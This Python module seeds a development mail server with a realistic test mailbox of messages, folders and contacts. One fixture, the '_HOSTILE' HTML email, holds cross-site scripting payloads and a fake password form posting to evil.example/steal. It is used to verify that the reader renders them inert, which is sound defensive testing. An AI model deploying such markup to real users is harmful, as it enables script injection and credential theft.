"""Dev-instance seed data for Mail: a realistic mailbox to look at.

About forty messages delivered as inbound mail would be (``delivery.deliver``), so they look
exactly like mail the server received: plain and HTML mail (one with an inline image), an
attachment, a four-message conversation with a reply from the mailbox's own Sent folder, a flagged
message, read and unread mail across a few weeks, a user folder tree (Projects with Alpha, and an
Archive), a meeting request, three contacts and one hostile-HTML message (everything dangerous in
it must come out inert in the reader).

A seeded mailbox has no inbox rules, so no delivery here records a rule's forward or reply. One
that did would be left ``composing`` for the relay's pass to compose
from the stored message: this seeding runs no composing step of its own.
"""

from __future__ import annotations

import base64
import json
from datetime import UTC, datetime, timedelta
from email.message import EmailMessage
from email.utils import format_datetime, formataddr

from sqlalchemy.orm import Session

from ...content.headerguard import DEFAULT_POLICY
from ...delivery import deliver
from ...eas.dataclasses.email import FLAG_KEY
from ...store import (
    Item,
    ItemProperty,
    Mailbox,
    SpecialFolder,
    create_folder,
    create_item,
    touch_item,
    update_item,
)
from ...store.constants import PT_UNICODE
from ...store.service import folder_by_role

#: A 1x1 PNG, the inline image of the HTML mail and a picture attachment.
_PNG = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5E"
    "rkJggg=="
)

_PEOPLE = (
    ("Ada Lovelace", "ada@example.net"),
    ("Grace Hopper", "grace@example.org"),
    ("Linus Torvalds", "linus@example.com"),
    ("Margaret Hamilton", "margaret@example.net"),
    ("Alan Turing", "alan@example.org"),
    ("Katherine Johnson", "katherine@example.com"),
    ("Dennis Ritchie", "dennis@example.net"),
    ("Barbara Liskov", "barbara@example.org"),
)

_SUBJECTS = (
    (
        "Lunch on Thursday?",
        "Are you free for lunch on Thursday? There is a new place near the station.",
    ),
    ("Invoice 2026-0412", "Please find the invoice for last month. Payment is due within 30 days."),
    ("Re: holiday photos", "Thanks for sending them over - the one at the lake is my favourite."),
    (
        "Your parcel is on its way",
        "Your parcel has been dispatched and should arrive within two working days.",
    ),
    ("Weekly report", "This week: three tickets closed, one carried over. Details below."),
    ("Book club", "We are reading something short this month. Suggestions welcome!"),
    ("Quick question about the budget", "Do we have the final numbers for the second quarter yet?"),
    ("Birthday plans", "Shall we surprise her on Saturday? I can bring the cake."),
    (
        "Security notice",
        "A new device signed in to your account. If this was you, no action is needed.",
    ),
    ("Minutes from Monday", "Attached are the minutes. Actions are marked in bold."),
)


def _address(name: str, address: str) -> str:
    return formataddr((name, address))


def _stamp(counter: list[int]) -> str:
    counter[0] += 1
    return f"<webdev-{counter[0]}@web-dev.invalid>"


def _message(
    sender: str,
    recipient: str,
    subject: str,
    text: str,
    *,
    when: datetime,
    message_id: str,
    html: str | None = None,
    in_reply_to: str | None = None,
    references: str | None = None,
    inline_image: bool = False,
    attachments: tuple[tuple[str, str, bytes], ...] = (),
    cc: str | None = None,
) -> bytes:
    message = EmailMessage(policy=DEFAULT_POLICY)
    message["From"] = sender
    message["To"] = recipient
    if cc:
        message["Cc"] = cc
    message["Subject"] = subject
    message["Date"] = format_datetime(when)
    message["Message-ID"] = message_id
    if in_reply_to:
        message["In-Reply-To"] = in_reply_to
    if references:
        message["References"] = references
    message.set_content(text)
    if html is not None:
        message.add_alternative(html, subtype="html")
        if inline_image:
            html_part = message.get_body(preferencelist=("html",))
            assert html_part is not None
            html_part.add_related(
                _PNG, "image", "png", cid="<logo@web-dev.invalid>", disposition="inline"
            )
    for name, content_type, data in attachments:
        main, _, sub = content_type.partition("/")
        message.add_attachment(data, maintype=main, subtype=sub, filename=name)
    return message.as_bytes()


def _invitation(organizer: str, attendee: str, when: datetime, counter: list[int]) -> bytes:
    start = (when + timedelta(days=2)).replace(hour=15, minute=0, second=0, microsecond=0)
    stamp = "%Y%m%dT%H%M%SZ"
    calendar = (
        "BEGIN:VCALENDAR\r\nPRODID:-//web-dev//EN\r\nVERSION:2.0\r\nMETHOD:REQUEST\r\n"
        "BEGIN:VEVENT\r\nUID:web-dev-mail-seed-1@web-dev.invalid\r\n"
        f"DTSTAMP:{when.strftime(stamp)}\r\nDTSTART:{start.strftime(stamp)}\r\n"
        f"DTEND:{(start + timedelta(hours=1)).strftime(stamp)}\r\n"
        "SUMMARY:Design review\r\nLOCATION:Meeting room 2\r\nSEQUENCE:0\r\n"
        f"ORGANIZER;CN=Organizer:mailto:{organizer}\r\n"
        f"ATTENDEE;CN=You;RSVP=TRUE;PARTSTAT=NEEDS-ACTION:mailto:{attendee}\r\n"
        "END:VEVENT\r\nEND:VCALENDAR\r\n"
    )
    message = EmailMessage(policy=DEFAULT_POLICY)
    message["From"] = _address("Organizer", organizer)
    message["To"] = attendee
    message["Subject"] = "Invitation: Design review"
    message["Date"] = format_datetime(when)
    message["Message-ID"] = _stamp(counter)
    message.set_content("You are invited to a design review.\n")
    message.add_alternative(calendar, subtype="calendar", params={"method": "REQUEST"})
    return message.as_bytes()


_HTML_NEWSLETTER = (
    '<table width="100%" bgcolor="#f4f4f8"><tr><td align="center">'
    '<img src="cid:logo@web-dev.invalid" width="48" height="48" alt="logo">'
    '<h2 style="color:#0a5cc4;font-family:Georgia,serif">Autumn newsletter</h2>'
    "<p>Hello! Here is what happened this month:</p>"
    "<ul><li><b>New</b> reading room opened</li><li>Opening hours changed</li></ul>"
    '<p><a href="https://example.net/news">Read more on the website</a></p>'
    '<img src="https://tracker.example.net/pixel.gif" width="1" height="1" alt="">'
    "</td></tr></table>"
)

_HOSTILE = (
    "<p>This message tries everything. If you can read this sentence, the rest is inert.</p>"
    '<script>document.body.innerHTML="HACKED"</script>'
    '<img src="https://tracker.example.net/hostile.gif" onerror="alert(1)">'
    '<a href="javascript:alert(document.cookie)">click me (a dead link)</a>'
    '<div style="position:fixed;top:0;left:0;width:100%;height:100%;'
    'background:url(https://tracker.example.net/x)">overlay</div>'
    '<form action="https://evil.example/steal"><input name="pw" type="password">'
    "<button>Sign in</button></form>"
    '<iframe src="https://evil.example"></iframe><svg onload="alert(1)"></svg>'
)


def _flag(item: Item) -> None:
    item.properties.append(
        ItemProperty(
            prop_key=FLAG_KEY,
            prop_type=PT_UNICODE,
            value_text=json.dumps({"Status": "2", "FlagType": "Flag for follow up"}),
        )
    )


def seed(session: Session, mailbox: Mailbox, *, address: str, peer: str) -> None:
    """Add the mail fixtures to one user's mailbox (delivered, as inbound mail would be)."""
    now = datetime.now(UTC)
    counter = [0]
    me = address
    peer_name = peer.split("@", 1)[0].title()
    peer_from = _address(peer_name, peer)

    def put(
        raw: bytes,
        age: timedelta,
        *,
        role: SpecialFolder = SpecialFolder.INBOX,
        folder=None,  # noqa: ANN001
        read: bool = False,
        flagged: bool = False,
    ) -> Item:
        item = deliver(
            session, mailbox, raw, folder_role=role, folder=folder, received_at=now - age
        )
        if read:
            update_item(session, item, is_read=True)
        if flagged:
            _flag(item)
            touch_item(session, item)
        return item

    # The two messages every dev instance has always had (the dev-instance test looks for them).
    put(
        _message(
            peer_from,
            me,
            "Welcome to the dev instance",
            "This mailbox was seeded by scripts/web_dev_instance.py.\n",
            when=now - timedelta(hours=2),
            message_id=_stamp(counter),
        ),
        timedelta(hours=2),
    )
    put(
        _message(
            _address("News", "news@example.invalid"),
            me,
            "A second message",
            "Plain text body.\n\nSecond paragraph.\n",
            when=now - timedelta(minutes=20),
            message_id=_stamp(counter),
        ),
        timedelta(minutes=20),
    )

    # An HTML newsletter with an inline image and a remote tracking pixel.
    put(
        _message(
            _address("Reading Room", "newsletter@example.net"),
            me,
            "Autumn newsletter",
            "Autumn newsletter - see the HTML version.\n",
            when=now - timedelta(hours=5),
            message_id=_stamp(counter),
            html=_HTML_NEWSLETTER,
            inline_image=True,
        ),
        timedelta(hours=5),
    )

    # A message with an attachment (a PDF and a picture) and a flag.
    put(
        _message(
            _address(*_PEOPLE[3]),
            me,
            "Minutes and sketch from Monday",
            "Attached are the minutes and the sketch.\n",
            when=now - timedelta(hours=9),
            message_id=_stamp(counter),
            attachments=(
                ("minutes.pdf", "application/pdf", b"%PDF-1.4\n% pretend minutes\n"),
                ("sketch.png", "image/png", _PNG),
            ),
        ),
        timedelta(hours=9),
        flagged=True,
    )

    # A four-message conversation with a reply from this mailbox's own Sent folder.
    first = _stamp(counter)
    second = _stamp(counter)
    mine = _stamp(counter)
    fourth = _stamp(counter)
    put(
        _message(
            peer_from,
            me,
            "Trip to the coast",
            "Shall we go to the coast next weekend? I can drive.\n",
            when=now - timedelta(days=3, hours=4),
            message_id=first,
        ),
        timedelta(days=3, hours=4),
        read=True,
    )
    put(
        _message(
            peer_from,
            me,
            "Re: Trip to the coast",
            "Saturday looks best - the forecast is good.\n",
            when=now - timedelta(days=2, hours=20),
            message_id=second,
            in_reply_to=first,
            references=first,
        ),
        timedelta(days=2, hours=20),
        read=True,
    )
    put(
        _message(
            _address("You", me),
            peer_from,
            "Re: Trip to the coast",
            "Saturday works for me. Leave at nine?\n",
            when=now - timedelta(days=2, hours=18),
            message_id=mine,
            in_reply_to=second,
            references=f"{first} {second}",
        ),
        timedelta(days=2, hours=18),
        role=SpecialFolder.SENT,
        read=True,
    )
    put(
        _message(
            peer_from,
            me,
            "Re: Trip to the coast",
            "Nine is perfect. I will bring sandwiches!\n",
            when=now - timedelta(hours=1, minutes=30),
            message_id=fourth,
            in_reply_to=mine,
            references=f"{first} {second} {mine}",
        ),
        timedelta(hours=1, minutes=30),
    )

    # A meeting request (Accept / Maybe / Decline in the reader).
    put(_invitation(peer, me, now - timedelta(hours=3), counter), timedelta(hours=3))

    # The hostile one.
    put(
        _message(
            _address("Totally Legit Bank", "security@bank.example.net"),
            me,
            "Hostile HTML test (everything dangerous is removed)",
            "Plain text part.\n",
            when=now - timedelta(hours=7),
            message_id=_stamp(counter),
            html=_HOSTILE,
        ),
        timedelta(hours=7),
    )

    # Folders: Projects (with Alpha) and Archive, each with a little mail.
    root = folder_by_role(session, mailbox.id, SpecialFolder.ROOT)
    assert root is not None
    projects = create_folder(
        session, mailbox_id=mailbox.id, parent_fid=root.fid, display_name="Projects"
    )
    alpha = create_folder(
        session, mailbox_id=mailbox.id, parent_fid=projects.fid, display_name="Alpha"
    )
    archive = create_folder(
        session, mailbox_id=mailbox.id, parent_fid=root.fid, display_name="Archive"
    )
    for index, folder in enumerate((projects, projects, alpha, archive, archive)):
        name, who = _SUBJECTS[index][0], _PEOPLE[index % len(_PEOPLE)]
        put(
            _message(
                _address(*who),
                me,
                f"{name} ({folder.display_name})",
                _SUBJECTS[index][1] + "\n",
                when=now - timedelta(days=6 + index),
                message_id=_stamp(counter),
            ),
            timedelta(days=6 + index),
            folder=folder,
            read=index % 2 == 0,
        )

    # A month of ordinary mail, read and unread.
    for index in range(26):
        subject, text = _SUBJECTS[index % len(_SUBJECTS)]
        who = _PEOPLE[(index * 3) % len(_PEOPLE)]
        age = timedelta(days=1 + index, hours=(index * 5) % 24)
        put(
            _message(
                _address(*who),
                me,
                subject if index < len(_SUBJECTS) else f"{subject} #{index}",
                f"{text}\n\nBest,\n{who[0]}\n",
                when=now - age,
                message_id=_stamp(counter),
            ),
            age,
            read=index % 3 != 0,
            flagged=index == 9,
        )

    # A draft, a message in Junk, and one in Deleted Items.
    put(
        _message(
            _address("You", me),
            _address(*_PEOPLE[0]),
            "Draft: thank you note",
            "Dear Ada, thank you for...\n",
            when=now - timedelta(hours=26),
            message_id=_stamp(counter),
        ),
        timedelta(hours=26),
        role=SpecialFolder.DRAFTS,
        read=True,
    )
    put(
        _message(
            _address("Prize Desk", "win@spam.example.net"),
            me,
            "You have won a prize!!!",
            "Click here to claim.\n",
            when=now - timedelta(days=2),
            message_id=_stamp(counter),
        ),
        timedelta(days=2),
        role=SpecialFolder.JUNK,
    )
    # Contacts, so the compose address field has something to suggest besides the directory.
    contacts = folder_by_role(session, mailbox.id, SpecialFolder.CONTACTS)
    if contacts is not None:
        for first, last, address in (
            ("Ada", "Lovelace", "ada@example.net"),
            ("Grace", "Hopper", "grace@example.org"),
            ("Alan", "Turing", "alan@example.org"),
        ):
            create_item(
                session,
                folder=contacts,
                message_class="IPM.Contact",
                subject=f"{first} {last}",
                properties=[
                    ItemProperty(prop_key=key, prop_type=PT_UNICODE, value_text=value)
                    for key, value in (
                        ("eas:Contacts:FirstName", first),
                        ("eas:Contacts:LastName", last),
                        ("eas:Contacts:Email1Address", address),
                    )
                ],
            )
    put(
        _message(
            _address(*_PEOPLE[5]),
            me,
            "Old thread nobody needs",
            "Nothing to see.\n",
            when=now - timedelta(days=20),
            message_id=_stamp(counter),
        ),
        timedelta(days=20),
        role=SpecialFolder.DELETED,
        read=True,
    )
